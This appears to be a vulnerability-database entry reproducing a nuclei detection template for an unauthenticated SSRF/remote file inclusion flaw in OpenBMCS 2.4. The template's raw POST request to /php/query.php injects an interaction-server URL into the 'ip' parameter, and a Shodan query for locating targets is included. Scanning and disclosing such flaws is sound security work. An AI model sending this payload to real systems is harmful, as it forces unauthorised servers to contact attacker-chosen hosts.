---
title: 'openbmcs-ssrf: OpenBMCS 2.4 - Server-Side Request Forgery / Remote File Inclusion'
cve: ''
severity: 中危
type: ''
vendor: ''
product: OpenBMCS
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/openbmcs/openbmcs-ssrf.yaml
biupoc_url: https://poc.biu.life/ti/aayxhfIJ4qXGNsbYxfZdB8xVdCfL2v1BnnR-zZTX0-tXu6phBfer2KUj8WEKV9kbS4o6SYOia0oLyHfQmoy8RLiYaVNj3LXMeqWuZ5fsN45Pa-5b0T_xN0diiuzIhFRxOcGYeWE2AQ
references:
- https://www.exploit-db.com/exploits/50670
- https://www.zeroscience.mk/advisories/ZSL-2022-5694.html
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/openbmcs/openbmcs-ssrf.yaml
- https://www.vulncheck.com/advisories/openbmcs-server-side-request-forgery-ssrf-via-phpqueryphp
- https://access.redhat.com/security/cve/cve-2021-47703
- https://www.cybersecurity-help.cz/vdb/SB2025031449
- https://cve.imfht.com/detail/CVE-2021-47703?lang=en
- https://euvd.enisa.europa.eu/enisa/EUVD-2021-34736
- https://www.cvedetails.com/version/2065019/Openbmcs-Openbmcs-2.4.html
---

# openbmcs-ssrf: OpenBMCS 2.4 - Server-Side Request Forgery / Remote File Inclusion

> 数据来源：[BiuPoC](https://poc.biu.life/ti/aayxhfIJ4qXGNsbYxfZdB8xVdCfL2v1BnnR-zZTX0-tXu6phBfer2KUj8WEKV9kbS4o6SYOia0oLyHfQmoy8RLiYaVNj3LXMeqWuZ5fsN45Pa-5b0T_xN0diiuzIhFRxOcGYeWE2AQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：OpenBMCS
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

OpenBMCS 2.4 is susceptible to unauthenticated server-side request forgery and remote file inclusion vulnerabilities within its functionalities. The application parses user supplied data in the POST parameter 'ip' to query a server IP on port 81 by default. Since no validation is carried out on the parameter, an attacker can specify an external domain and force the application to make an HTTP request to an arbitrary destination host.

## PoC

```yaml
id: openbmcs-ssrf

info:
  name: OpenBMCS 2.4 - Server-Side Request Forgery /  Remote File Inclusion
  author: dhiyaneshDK
  severity: medium
  description: OpenBMCS 2.4 is susceptible to unauthenticated server-side request forgery and remote file inclusion vulnerabilities within its functionalities. The application parses user supplied data in the POST parameter 'ip' to query a server IP on port 81 by default. Since no validation is carried out on the parameter, an attacker can specify an external domain and force the application to make an HTTP request to an arbitrary destination host.
  reference:
    - https://www.exploit-db.com/exploits/50670
    - https://securityforeveryone.com/tools/openbmcs-unauth-ssrf-rfi-vulnerability-scanner
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:H/PR:N/UI:N/S:C/C:H/I:N/A:N
    cvss-score: 6.8
    cwe-id: CWE-918
  metadata:
    max-request: 1
    shodan-query: http.favicon.hash:1550906681
  tags: ssrf,oast,openbmcs,edb,misconfig,vuln

http:
  - raw:
      - |
        POST /php/query.php HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded; charset=UTF-8

        ip={{interactsh-url}}:80&argu=/

    matchers-condition: and
    matchers:
      - type: word
        part: interactsh_protocol # Confirms the DNS Interaction
        words:
          - "http"

      - type: status
        status:
          - 302
# digest: 490a0046304402201ba3c56d3cd7e7ff1929c6bf5c9a23862421a8565db4714cc1d45f88871cb2cd0220147890ab5e34f6555590cdde2ab557d5c9851a6cde83ae5145544a9d6e29c269:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_openbmcs-ssrf-openbmcs-2-4-server-side-request-forgery-remote-file-inclusion.yaml`](../../pocs/2025/2025_openbmcs-ssrf-openbmcs-2-4-server-side-request-forgery-remote-file-inclusion.yaml)


## 参考链接

- https://www.exploit-db.com/exploits/50670
- https://www.zeroscience.mk/advisories/ZSL-2022-5694.html
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/openbmcs/openbmcs-ssrf.yaml
- https://www.vulncheck.com/advisories/openbmcs-server-side-request-forgery-ssrf-via-phpqueryphp
- https://access.redhat.com/security/cve/cve-2021-47703
- https://www.cybersecurity-help.cz/vdb/SB2025031449
- https://cve.imfht.com/detail/CVE-2021-47703?lang=en
- https://euvd.enisa.europa.eu/enisa/EUVD-2021-34736
- https://www.cvedetails.com/version/2065019/Openbmcs-Openbmcs-2.4.html
